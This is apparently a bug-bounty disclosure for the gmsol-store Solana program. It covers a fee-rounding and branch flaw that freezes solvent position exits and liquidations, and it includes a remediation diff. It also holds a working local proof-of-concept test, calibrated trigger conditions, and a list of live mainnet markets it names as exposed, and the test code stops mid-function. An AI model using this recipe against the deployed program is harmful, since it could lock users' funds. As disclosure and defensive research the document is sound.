# GMTrade (`gmsol-store`) — Finding `c06da2`

**Title:** Incomplete Payment-Branch Predicate in `CollateralProcessor::pay_for_fees_excluding_funding` + Split `validate_market_balances` Causes Unbacked Liability Accounting & Non-Self-Healing `InvalidTokenBalance` Position-Exit / Liquidation Freeze

---

## 1. Scope, Live Program Parity & Immunefi Impact Mapping

- **Target Repository & Program:** `gmsol-labs/gmx-solana` — `gmsol-store` (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`)
- **Live Mainnet Build Parity:** `git diff 8af1e70..15bedeb` across `crates/model/src/action/decrease_position/collateral_processor.rs`, `programs/store/src/states/market/utils.rs`, and `programs/store/src/ops/market.rs` is empty — the verified live mainnet build (`8af1e70`) and `main` HEAD (`15bedeb`) execute identical code on every affected line.
- **Immunefi Verbatim Impact Class:**
  - **Primary:** **`Temporary freezing of funds`** (**High**) — solvent user position exits (`MarketDecrease`) and sole-position liquidations (`PositionCut(Liquidate)`) fail with `InvalidTokenBalance` (`AnchorError 6006 / 0x1776`), and cannot be recovered by any unprivileged user or direct SPL token transfer until a privileged `MARKET_KEEPER` invokes `market_transfer_in`.
  - **Secondary:** **`Griefing (damage to users or protocol)`** (Medium floor) and unbacked GT fee-value accounting surviving post-audit commit `e2aa230` (`fix(model): credit GT from collected fees (#472)`).
- **Prior-Art & Exclusion Clearance:**
  - **Distinct from `#102403` and commit `e2aa230` (`#472`):** Commit `e2aa230` modified `decrease_position/mod.rs` and `params/fee.rs` so `paid_order_and_borrowing_fee_value` is cleared when `clear_uncollected_fees_excluding_funding()` executes in the `else` branch. Here, the defective predicate at `collateral_processor.rs:538` skips the `else` branch entirely, so `clear_uncollected_fees_excluding_funding()` is never invoked even on `15bedeb`.
  - **Branch-predicate state-machine defect (not a rounding error exclusion):** The root defect is an incomplete state-machine branch predicate at `collateral_processor.rs:538` (`if remaining_cost.is_zero() && paid_in_secondary_output_amount.is_zero()`), which omits verifying `*paid_in_collateral_amount == cost_amount`. When secondary-token conversion truncates a non-zero unpaid fee residual to `0`, the branch misclassifies a partial payment as a 100% completed fee payment and mints unbacked pool + claimable-fee liabilities (`fees.for_pool() + fees.for_receiver()`). That internal over-crediting becomes a durable freeze because of two Solana-specific store mechanics (`states/market/utils.rs:20-102` and `lib.rs:1448-1451`).

---

## 2. Exact Root Cause & Source Line Citations

### Component A — Unchecked Floor Conversion in `do_pay_for_cost`
- **File:** `crates/model/src/action/decrease_position/collateral_processor.rs:97-101, 171-213`
- At lines `97-98`, converting `cost` into primary output tokens explicitly rounds **up** (`checked_round_up_div`) so costs are never under-collected.
- However, after primary output and remaining collateral are exhausted (`remaining_cost_in_output_token = delta > 0`), lines `171-178` convert the unpaid residual into the secondary (PnL) token using **floor** division (`checked_mul_div`):

```rust
let mut remaining_cost_in_secondary_output_token = remaining_cost_in_output_token
    .checked_mul_div(
        self.output_token_price().pick_price(false),
        self.pnl_token_price().pick_price(false),
    )
```

- Whenever the collateral token has a lower unit price than the PnL token (`out_p < pnl_p`) and `0 < delta < pnl_p / out_p`:
  - `remaining_cost_in_secondary_output_token` evaluates to **`0`**.
  - Lines `180-207` deduct `0` from `secondary_output_amount` (`paid_in_secondary_output_amount = 0`).
  - Line `209` sets `*cost = 0 * pnl_p = 0`.
  - `do_pay_for_cost` returns `Ok((paid_in_collateral_amount = cost_amount - delta, paid_in_secondary_output_amount = 0))` with `remaining_cost == 0`, so `pay_for_cost` neither reverts with `InsufficientFundsToPayForCosts` (on non-insolvent closes) nor flags `InsolventCloseStep::Fees` (on liquidations / insolvent closes).

### Component B — Defective Full-Payment Branch Predicate in `pay_for_fees_excluding_funding`
- **File:** `crates/model/src/action/decrease_position/collateral_processor.rs:520-571`

```rust
if remaining_cost.is_zero() && paid_in_secondary_output_amount.is_zero() {
    let is_collateral_token_long = processor.state.is_output_token_long;
    processor.market.apply_delta(
        is_collateral_token_long,
        &fees.for_pool()?.to_signed()?,
    )?;
    processor.market.apply_delta_to_claimable_fee_pool(
        is_collateral_token_long,
        &fees.for_receiver()?.to_signed()?,
    )?;
} else {
    processor.pay_to_primary_pool(
        &paid_in_collateral_amount.to_signed()?,
        &paid_in_secondary_output_amount.to_signed()?,
    )?;
    fees.clear_uncollected_fees_excluding_funding();
}
```

- Because `remaining_cost == 0` and `paid_in_secondary_output_amount == 0`, execution enters the **`if` (full-payment) branch** even though `paid_in_collateral_amount == cost_amount - delta < cost_amount`:
  1. `primary_pool + claimable_fee_pool` is credited by the full `cost_amount` instead of `paid_in_collateral_amount`, minting **`+delta` of unbacked internal liability**.
  2. `fees.clear_uncollected_fees_excluding_funding()` is skipped, leaving `paid_order_and_borrowing_fee_value` non-zero (unbacked GT fee credit).

### Component C — Split Conservation Check & Non-Self-Healing Shared-Vault Counter (Solana-Specific)
- **File:** `programs/store/src/states/market/utils.rs:20-102` (invoked at `ops/order.rs:1933, 2287` and `ops/market.rs:386, 446`)
- **Split check masks committed insolvency:** Lines `65-71` assert `balance >= min_token_balance` (where `min_token_balance = primary + swap_impact + claimable_fee`), and lines `91-97` independently assert `balance >= collateral_amount`. It **never** asserts the joint conservation invariant `balance >= min_token_balance + collateral_amount`.
  - **Two-position cascade (`col_B >= delta`):** When Position A settles with `+delta` phantom liability, `balance = min_0 + col_B >= min_0 + delta`, so **`validate_market_balances` passes and the unbacked deficit commits to on-chain state**. When solvent Position B subsequently attempts a normal full close (removing `col_B`), `balance` drops to `min_0 < min_0 + delta` and **reverts with `InvalidTokenBalance` (`AnchorError 6006 / 0x1776`)**.
  - **Sole position (`col_other == 0`):** Even `PositionCut(Liquidate)` on the under-collateralized position immediately reverts with `InvalidTokenBalance` (`0x1776`), leaving the position unliquidatable.
- **Zero permissionless recovery on Solana:** As documented at `states/market/utils.rs:23-26`, Solana uses shared market vaults, so `validate_market_balances` reads **only** the per-market internal counter `market.state.other.{long,short}_token_balance` (never the SPL token vault balance). A direct SPL transfer into the vault does **not** increment `other.{long,short}_token_balance`. The only direct top-up instruction that calls `record_transferred_in_by_token` (`ops/market.rs:116`) is `market_transfer_in`, strictly gated by `#[access_control(internal::Authenticate::only_market_keeper(&ctx))]` (`programs/store/src/lib.rs:1448-1451`).

---

## 3. Verified Live Mainnet Preconditions (Read-Only Snapshot)

Read-only query of `Store@8af1e70` (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`) at slot `479188925`:
- **6 active enabled `[WGMX-USDC]` markets** have literal `slack_L == 0` (`other.long_token_balance == primary + swap_impact + claimable_fee`) and `col_L == 0` (`flags = 17`: `Enabled | GTEnabled`), plus 2 near-zero-slack markets (`TAO = 2`, `ZEC = 16`).
- On these `[WGMX-USDC]` markets, `WGMX` (9 decimals) vs `USDC` (6 decimals) yields `pnl_p / out_p ≈ 66` raw `WGMX` units (`> 0` slack), so a **single** transition commits a deficit exceeding the market's entire slack. On `[BTC/ETH/SOL - USDC]` markets, the window is even larger (`~60..1,500+` raw units).

| Live Market (`flags = 17`) | Mainnet Market PDA | `other.long_token_balance` | `expected_min_long` | `slack_L` | `col_L` |
| :--- | :--- | ---: | ---: | :---: | :---: |
| `ARB/USD[WGMX-USDC]` | `7JeGFwPjvxUcC3roYcMxcJVTQ3VqwPQoWEDaKCnzD1Fr` | `13,671,418,491,052` | `13,671,418,491,052` | **`0`** | `0` |
| `WLD/USD[WGMX-USDC]` | `5PQpUVKqc2DwqRVVdY8L6DcPCZdimmwKm1tkPnBywrN8` | `13,476,698,665,361` | `13,476,698,665,361` | **`0`** | `0` |
| `NEAR/USD[WGMX-USDC]` | `5KVS3XFHHWw9NmiE5yHwuSk4kL4pbEbgce5vMqztbZEy` | `8,617,860,057,966` | `8,617,860,057,966` | **`0`** | `0` |
| `LIT/USD[WGMX-USDC]` | `8tVgfajQ7MYdBZE7qkV1FJHvuS2rZnze5zH2W5xjbwJQ` | `6,821,559,505,596` | `6,821,559,505,596` | **`0`** | `0` |
| `VVV/USD[WGMX-USDC]` | `4ZAyBGrGicEzr9SgrvH7VnwNPHR72wcojctndLgzueM1` | `6,701,331,056,397` | `6,701,331,056,397` | **`0`** | `0` |
| `ONDO/USD[WGMX-USDC]` | `GU9Wx1n9CEF6kuiaTMTz6it2qmSQduAxjo7JeA6RMvod` | `3,509,629,087,627` | `3,509,629,087,627` | **`0`** | `0` |
| `TAO/USD[WGMX-USDC]` | `5ZWsf74tDHZ3BFgsqo6jY3bzoXYAorqgqmkKc3WKvwEs` | `7,199,370,374,102` | `7,199,370,374,100` | **`2`** | `0` |
| `ZEC/USD[WGMX-USDC]` | `6M9j6yA5ADXJZ1qFm5J7bgdS24DayTEHSa2jKoUo8jtd` | `9,741,804,344,441` | `9,741,804,344,425` | **`16`** | `0` |

**Token-Side Symmetry:** `do_pay_for_cost` (`collateral_processor.rs:171-178`) and `validate_market_balance_for_the_given_token` (`states/market/utils.rs:36-71`) are symmetric across `is_output_token_long`: the sole mathematical condition is `out_p < pnl_p` (per-raw-unit price of collateral `<` per-raw-unit price of the PnL token) with `slack < pnl_p / out_p`. In the local test on `fETH/fETH/USDH` (Long position with `USDH` collateral, `is_output_token_long = false`), `USDH` (`6` dec, `1e14`) `<` `fETH` (`6` dec, `~1.34e17`) gives a `~1,344`-unit window. On the 6 live mainnet zero-slack `[WGMX-USDC]` markets (Short position with `WGMX` collateral, `is_output_token_long = true`), `WGMX` (`9` dec, `~1.5e12`) `<` `USDC` (`6` dec, `1e14`) gives a `~66`-raw-unit window strictly larger than `slack_L == 0`.

---

## 4. Local BPF Runtime Reproduction (Zero Edits to `programs/`)

All three tests in `tests/anchor_test/poc_c06da2.rs` execute against the **unmodified compiled `gmsol-store` BPF program** (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`) on a fresh local `solana-test-validator` using **mainnet-parity fee configuration** (`0.05%` order fees, `37%` fee receiver factor, default `0.20%` `LiquidationFeeFactor`, default `0.50%` `MinCollateralFactorForLiquidation`) and realistic prices (`fETH = $1,500`, `USDH = $1`, natural `~10%` drop):

```bash
GMSOL_TEST=c06da2 EXTRA_CARGO_ARGS="--nocapture --test-threads=1" RUST_LOG=info \
  anchor test -- --features mock --features devnet,test-only,migration
```

Full unedited capture: `poc_logs/c06da2.log` (`3 passed; 0 failed; finished in 64.42s`).

### Test 1 — `c06da2_committed_phantom_credit_freezes_solvent_position`

1. **Step 0 (Zero-slack `fETH/fETH/USDH` market):**
   - `primary_short = 150,000,000,000`, `swap_impact_short = 0`, `claimable_fee_short = 0`, `expected_min_short = 150,000,000,000`, `collateral_sum_short = 0`, `counter_short = 150,000,000,000`, `vault_balance = 150,000,000,000`.
2. **Step 1 (Solvent Position B):** `USER_1` opens a `$100` USDH collateral, `$10` size Long (`size_in_tokens = 6,665`, `collateral = 99,995,000` after `5,000` raw USDH `0.05%` open fee).
3. **Step 2 (Calibrated Position A):** `DEFAULT_USER` opens a `$1.05` USDH collateral, `$10` size Long (`size_in_tokens = 6,665`, `collateral = 1,045,000` after `5,000` raw USDH `0.05%` open fee).
4. **Step 3 (Committed Phantom Deficit via Natural `-10.38%` Drop `$1,500.00 -> $1,344.26`):**
   - Position A's full `market_decrease` **succeeds on-chain** because `validate_market_balances` checks `counter_short >= expected_min_short` and `counter_short >= collateral_sum_short` separately (masked by `USER_1`'s `99,995,000` collateral).
   - Post-close on-chain state:
     - `primary_short = 150,001,049,951`, `claimable_fee_short = 5,550`, `expected_min_short = 150,001,055,501`
     - `collateral_sum_short = 99,995,000`
     - `total_liabilities = 150,101,050,501` vs `counter_short = 150,101,050,000`
     - **`committed_deficit = 501` raw USDH** (`$0.000501`).
5. **Step 4 (Solvent User Frozen):** `USER_1` submits a normal full `market_decrease` on their 100% solvent `$98.95`-equity position. Execution **reverts** with `AnchorError 6006 (0x1776)`:
   ```text
   Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150002101002, balance=150002100501
   Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
   Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
   ```
   (`expected - balance = 150,002,101,002 - 150,002,100,501 = 501` raw USDH.)
6. **Step 5 (Direct SPL Donation Fails to Unfreeze):** Donating `1,000,000` raw USDH (`$1.00`, ~2,000x the deficit) directly to the market vault raises `vault_balance` to `150,102,050,000` while `counter_short` stays unchanged at `150,101,050,000`. Re-attempting `USER_1`'s full `market_decrease` **still reverts** with the identical `expected=150002101002, balance=150002100501` (`0x1776`).
7. **Step 6 (Privileged Keeper-Only Recovery):** `MARKET_KEEPER` invokes `market_transfer_in` for the exact `501` raw USDH deficit. Immediately after, `USER_1`'s full `market_decrease` **succeeds**, returning `98,949,499` raw USDH (`$98.949499`) to `USER_1` and restoring `counter_short == expected_min_short == 150,002,101,002`.

**Reachability Without Oracle Control:** No oracle manipulation is required in production. Any normal `StopLossDecrease` / `LimitDecrease` trigger order, natural liquidation, or borrowing/funding accrual crossing the `(fee - pnl_p / out_p, fee)` residual window triggers the exact same floor-to-zero branch. Crucially, the impact is decoupled from the tiny `501`-unit (`$0.000501`) deficit: once committed while masked by another position's collateral, it freezes **100%** of the solvent counterparty's full close regardless of position size (`$98.95` in the test; arbitrarily large positions on mainnet).

**Why Partial Withdrawal Does Not Mitigate the Freeze:** Because `ExecuteDecreaseOrderV2` reverts with `InvalidTokenBalance` (`0x1776`) on full close, the solvent user cannot exit their position. Even attempting a manual partial collateral withdrawal cannot close the position (which must remain open above `min_collateral_value = $1.00`, forcing ongoing directional and borrowing-fee exposure until `MARKET_KEEPER` intervenes via `market_transfer_in`), and as Test 2 proves, once no other collateral masks the side, even `PositionCut(Liquidate)` reverts with `InvalidTokenBalance` (`0x1776`).

### Test 2 — `c06da2_sole_position_liquidation_reverts_invalid_token_balance`

- Starting from zero slack with `col_other == 0` (`counter_short = expected_min_short = 150,002,101,002`), opens a sole Long position (`$1.05` USDH collateral, `$10` size, `collateral = 1,045,000`).
- Under a natural `-10.18%` fETH drop (`$1,500.00 -> $1,347.26`), the position is liquidatable under default `LiquidationFeeFactor = 0.20%` and default `MinCollateralFactorForLiquidation = 0.50%`, with a `501` raw USDH fee shortfall floored to `0` raw fETH.
- `PositionCut(Liquidate)` **reverts** with `AnchorError 6006 (0x1776)`:
  ```text
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150003151503, balance=150003151002
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
  ```

### Test 3 — `c06da2_spl_donation_cannot_repair_internal_counter`

- Direct SPL transfer of `1,000,000` raw `fETH` into the market vault moves `vault_balance` from `100,000,000` to `101,000,000` while `internal_counter` remains `100,000,000`.
- Only keeper-authorized `market_transfer_in` for `1,000,000` increments `internal_counter` to `101,000,000` (`vault_balance = 102,000,000`).

### Verbatim Excerpt from `poc_logs/c06da2.log`

```text
STEP 0: initial zero-slack short-side state primary_short=150000000000 swap_impact_short=0 claimable_fee_short=0 expected_min_short=150000000000 collateral_sum_short=0 counter_short=150000000000 vault_balance=150000000000
STEP 1: USER_1 opened solvent Position B ($100 col, $10 size) pos_b=46pW7zCLYrGTSHm9wzZudSXoo5CWu4esREbAjY3DFFvt collateral=99995000 size_in_usd=1000000000000000000000 size_in_tokens=6665
STEP 2: DEFAULT_USER opened Position A ($1.05 col, $10 size) pos_a=7XU4FPP2gPpkLbaxFFo3S3oHt5FSDjk1Nh6v8EHjsYsz collateral=1045000 size_in_usd=1000000000000000000000 size_in_tokens=6665
STEP 3: natural ~10% fETH drop calibrated for floor-to-zero window feth_entry_price_1e18=1500000000000000000000 feth_exit_price_1e18=1344261065266316570000 target_loss_usdh=1040500 target_rem_col=4500
STEP 3 COMMITTED: Position A close succeeded on-chain (masked by USER_1 collateral); strict conservation broken s_after_a=ShortSideSnapshot { primary_short: 150001049951, swap_impact_short: 0, claimable_fee_short: 5550, expected_min_short: 150001055501, collateral_sum_short: 99995000, counter_short: 150101050000, vault_balance: 150101050000 } total_liabilities=150101050501 committed_deficit=501
STEP 4 FROZEN: USER_1 solvent full close reverted ... invalid token balance: Less than expected min token balance excluding collateral amount, expected=150002101002, balance=150002100501
STEP 5: donated 1,000,000 USDH directly to market vault donation_amount=1000000
STEP 5 STATE after direct SPL donation ... counter_short: 150101050000, vault_balance: 150102050000
STEP 5 STILL FROZEN: SPL donation did not clear InvalidTokenBalance ... expected=150002101002, balance=150002100501
STEP 6: MARKET_KEEPER executed market_transfer_in for exact deficit topup_amount=501
STEP 6 RECOVERED: USER_1 solvent exit succeeded ONLY after keeper market_transfer_in user_b_usdh_before=0 user_b_usdh_after=98949499 returned_to_user_b=98949499 s_final=ShortSideSnapshot { primary_short: 150002093602, swap_impact_short: 0, claimable_fee_short: 7400, expected_min_short: 150002101002, collateral_sum_short: 0, counter_short: 150002101002, vault_balance: 150003101002 }
SOLE-LIQ CONFIRMED: PositionCut(Liquidate) reverted with InvalidTokenBalance (0x1776) ... expected=150003151503, balance=150003151002
c06da2 donation test confirmed: 1000000 SPL donation left internal counter at 100000000 (vault=101000000); only keeper market_transfer_in moved counter to 101000000.
test result: ok. 3 passed; 0 failed; 0 ignored; 0 measured; 103 filtered out; finished in 64.42s
```

---

## 5. Minimal Verified Defensive Remediation Patch

```diff
--- a/crates/model/src/action/decrease_position/collateral_processor.rs
+++ b/crates/model/src/action/decrease_position/collateral_processor.rs
@@ -169,7 +169,7 @@ where
         }
 
         let mut remaining_cost_in_secondary_output_token = remaining_cost_in_output_token
-            .checked_mul_div(
+            .checked_mul_div_ceil(
                 self.output_token_price().pick_price(false),
                 self.pnl_token_price().pick_price(false),
             )
@@ -535,7 +535,10 @@ where
                  paid_in_collateral_amount,
                  paid_in_secondary_output_amount,
                  remaining_cost| {
-                    if remaining_cost.is_zero() && paid_in_secondary_output_amount.is_zero() {
+                    if remaining_cost.is_zero()
+                        && paid_in_secondary_output_amount.is_zero()
+                        && *paid_in_collateral_amount == cost_amount
+                    {
                         let is_collateral_token_long = processor.state.is_output_token_long;
                         processor.market.apply_delta(
                             is_collateral_token_long,
```

- **Defense-in-depth Store hardening (optional third hunk):** In `programs/store/src/states/market/utils.rs:65-97`, validate the combined conservation invariant `balance >= min_token_balance.checked_add(collateral_amount)?` so an unbacked liability can never be masked by other open positions' collateral.

---

## 6. Unmodified PoC Source (`tests/anchor_test/poc_c06da2.rs`)

```rust
//! c06da2 — Incomplete payment-branch predicate in
//! `CollateralProcessor::pay_for_fees_excluding_funding` + split
//! `validate_market_balances` causes unbacked liability accounting &
//! non-self-healing `InvalidTokenBalance` position-exit / liquidation freeze.
//!
//! All three integration tests run against the real, unmodified `gmsol-store`
//! BPF program (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`) on a local
//! validator with realistic mainnet-parity fee parameters (`0.05%` order fee,
//! `37%` fee receiver factor, default `LiquidationFeeFactor = 0.20%`, default
//! `MinCollateralFactorForLiquidation = 0.50%`) and natural ~10% price moves.

use std::collections::HashMap;
use std::time::{SystemTime, UNIX_EPOCH};

use anchor_spl::associated_token::spl_associated_token_account::get_associated_token_address;
use anchor_spl::token::TokenAccount;
use gmsol_chainlink_datastreams::chainlink_data_streams_report::{
    feed_id::ID as ReportId, report::v3::ReportDataV3,
};
use gmsol_sdk::client::ops::OracleOps;
use gmsol_sdk::client::pull_oracle::PullOraclePriceConsumer;
use gmsol_sdk::constants::MARKET_USD_UNIT;
use gmsol_sdk::ops::{ExchangeOps, MarketOps};
use gmsol_sdk::Client;
use gmsol_solana_utils::make_bundle_builder::MakeBundleBuilder;
use gmsol_solana_utils::signer::SignerRef;
use gmsol_utils::market::MarketConfigKey;
use gmsol_utils::oracle::PriceProviderKind;
use num_bigint::BigInt;
use solana_sdk::pubkey::Pubkey;

use crate::anchor_test::setup::{current_deployment, CurrentOrderTimestamp, Deployment};

/// Chainlink Data Streams feed id configured for `fETH` in the test deployment.
const ETH_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x59, 0x84, 0x3a, 0x54, 0x3e, 0xe2, 0xfe, 0x41, 0x4d, 0xc1, 0x4c, 0x7e, 0x79, 0x20,
    0xef, 0x10, 0xf4, 0x37, 0x29, 0x90, 0xb7, 0x9d, 0x63, 0x61, 0xcd, 0xc0, 0xdd, 0x1b, 0xa7, 0x82,
];

/// Chainlink Data Streams feed id configured for `USDH` in the test deployment.
const USDT_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x28, 0x74, 0x07, 0x72, 0x16, 0x15, 0x59, 0x26, 0xe2, 0x6c, 0x15, 0x9c, 0x1c, 0x20,
    0xa5, 0x72, 0x92, 0x13, 0x71, 0xd9, 0xde, 0x60, 0x5f, 0xe9, 0x63, 0x3e, 0x48, 0xd1, 0x36, 0xf9,
];

const USDH_PRICE_1E18: u128 = 1_000_000_000_000_000_000; // $1.00
const FETH_ENTRY_PRICE_1E18: u128 = 1_500_000_000_000_000_000_000; // $1,500.00

/// Mainnet-parity fee constants (`MARKET_USD_UNIT = 1e20` = 100%).
const ORDER_FEE_5_BPS: u128 = 50_000_000_000_000_000; // 0.05%
const ORDER_FEE_RECEIVER_37_PCT: u128 = 37_000_000_000_000_000_000; // 37%

/// Build a full (uncompressed) Chainlink Data Streams V3 report blob accepted
/// by the in-repo mock Chainlink verifier and decoded by `gmsol-store`.
fn craft_full_report_v3(feed_id: [u8; 32], price_1e18: u128, ts: u32, expires_at: u32) -> Vec<u8> {
    let p = BigInt::from(price_1e18);
    let data = ReportDataV3 {
        feed_id: ReportId(feed_id),
        valid_from_timestamp: ts,
        observations_timestamp: ts,
        native_fee: BigInt::from(0u8),
        link_fee: BigInt::from(0u8),
        expires_at,
        benchmark_price: p.clone(),
        bid: p.clone(),
        ask: p,
    };
    let blob = data.abi_encode().expect("abi encode v3 report");

    let mut payload = Vec::with_capacity(96 + 64 + blob.len());
    payload.extend_from_slice(&[0u8; 96]);
    let mut offset = [0u8; 32];
    offset[24..32].copy_from_slice(&128u64.to_be_bytes());
    payload.extend_from_slice(&offset);
    let mut length = [0u8; 32];
    length[24..32].copy_from_slice(&(blob.len() as u64).to_be_bytes());
    payload.extend_from_slice(&length);
    payload.extend_from_slice(&blob);
    payload
}

fn now_unix() -> u32 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as u32
}

#[allow(clippy::too_many_arguments)]
async fn init_and_post_feed(
    client: &Client<SignerRef>,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    token: &Pubkey,
    feed_id_bytes: [u8; 32],
    index: u16,
    price_1e18: u128,
    ts: u32,
    expires_at: u32,
) -> eyre::Result<Pubkey> {
    let feed_id = Pubkey::new_from_array(feed_id_bytes);
    let (rpc, feed) = client.initialize_price_feed(
        store,
        index,
        PriceProviderKind::ChainlinkDataStreams,
        token,
        &feed_id,
    );
    rpc.send().await?;
    let report = craft_full_report_v3(feed_id_bytes, price_1e18, ts, expires_at);
    client
        .update_price_feed_with_chainlink(store, &feed, verifier, access_controller, &report)?
        .send_without_preflight()
        .await?;
    Ok(feed)
}

#[allow(clippy::too_many_arguments)]
async fn execute_order_offline(
    deployment: &Deployment,
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    oracle: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    order: &Pubkey,
    feth_price_1e18: u128,
    base_index: u16,
) -> eyre::Result<()> {
    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        feth_price_1e18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);

    let mut builder = keeper.execute_order(store, oracle, order, false)?;
    builder
        .add_alt(deployment.common_alt().clone())
        .add_alt(deployment.market_alt().clone());
    let mut exec = CurrentOrderTimestamp {
        execute: &mut builder,
        clock_client: keeper,
    };
    exec.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    exec.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn liquidate_offline(
    deployment: &Deployment,
    keeper: &Client<SignerRef>,
    oracle: &Pubkey,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    position: &Pubkey,
    feth_price_1e18: u128,
    base_index: u16,
) -> eyre::Result<()> {
    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        feth_price_1e18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);

    let mut builder = keeper.liquidate(oracle, position)?;
    builder.recent_timestamp(Deployment::clock_timestamp(keeper).await?);
    builder.add_alt(deployment.common_alt().clone());
    builder.add_alt(deployment.market_alt().clone());
    builder.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    builder
        .build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

#[derive(Debug, Clone, Copy)]
struct ShortSideSnapshot {
    primary_short: u128,
    swap_impact_short: u128,
    claimable_fee_short: u128,
    expected_min_short: u128,
    collateral_sum_short: u128,
    counter_short: u64,
    vault_balance: u64,
}

impl ShortSideSnapshot {
    fn total_liabilities(&self) -> u128 {
        self.expected_min_short + self.collateral_sum_short
    }

    fn deficit(&self) -> u128 {
        self.total_liabilities()
            .saturating_sub(self.counter_short as u128)
    }
}

async fn snap_short_side(
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    market_token: &Pubkey,
    usdh_vault: &Pubkey,
) -> eyre::Result<ShortSideSnapshot> {
    let m = keeper.market_by_token(store, market_token).await?;
    let primary_short = m.state.pools.primary.pool.short_token_amount;
    let swap_impact_short = m.state.pools.swap_impact.pool.short_token_amount;
    let claimable_fee_short = m.state.pools.claimable_fee.pool.short_token_amount;
    let expected_min_short = primary_short + swap_impact_short + claimable_fee_short;
    let collateral_sum_short = m.state.pools.collateral_sum_for_long.pool.short_token_amount
        + m.state.pools.collateral_sum_for_short.pool.short_token_amount;
    let counter_short = m.state.other.short_token_balance;
    let vault_balance = keeper
        .account::<TokenAccount>(usdh_vault)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    Ok(ShortSideSnapshot {
        primary_short,
        swap_impact_short,
        claimable_fee_short,
        expected_min_short,
        collateral_sum_short,
        counter_short,
        vault_balance,
    })
}

fn assert_invalid_token_balance(err: &eyre::Report, context: &str) {
    let msg = format!("{err:?}");
    assert!(
        msg.contains("InvalidTokenBalance")
            || msg.contains("0x1776")
            || msg.contains("6006")
            || msg.contains("min token balance"),
        "{context}: expected InvalidTokenBalance (AnchorError 6006 / 0x1776), got: {msg}"
    );
}

/// Apply realistic mainnet-parity order fee config (`0.05%` order fee, `37%`
/// fee receiver factor) while keeping default `LiquidationFeeFactor` (`0.20%`)
/// and default `MinCollateralFactorForLiquidation` (`0.50%`) untouched.
async fn configure_mainnet_parity_fees(
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    market_token: &Pubkey,
) -> eyre::Result<()> {
    for (key, val) in [
        (
            MarketConfigKey::OrderFeeFactorForPositiveImpact,
            ORDER_FEE_5_BPS,
        ),
        (
            MarketConfigKey::OrderFeeFactorForNegativeImpact,
            ORDER_FEE_5_BPS,
        ),
        (
            MarketConfigKey::OrderFeeReceiverFactor,
            ORDER_FEE_RECEIVER_37_PCT,
        ),
    ] {
        keeper
            .update_market_config_by_key(store, market_token, key, &val)?
            .send_without_preflight()
            .await?;
    }
    Ok(())
}

/// Ensure the `fETH/fETH/USDH` market has realistic liquidity seeded if empty.
#[allow(clippy::too_many_arguments)]
async fn ensure_liquidity_seeded(
    deployment: &Deployment,
    user: &Client<SignerRef>,
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    oracle: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    market_token: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    usdh_vault: &Pubkey,
    base_index: u16,
) -> eyre::Result<()> {
    let snap = snap_short_side(keeper, store, market_token, usdh_vault).await?;
    if snap.primary_short > 0 {
        return Ok(());
    }

    // Seed 100 fETH ($150,000) and 150,000 USDH ($150,000).
    let long_seed = 100_000_000u64;
    let short_seed = 150_000_000_000u64;
    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_USER, long_seed)
        .await?;
    deployment
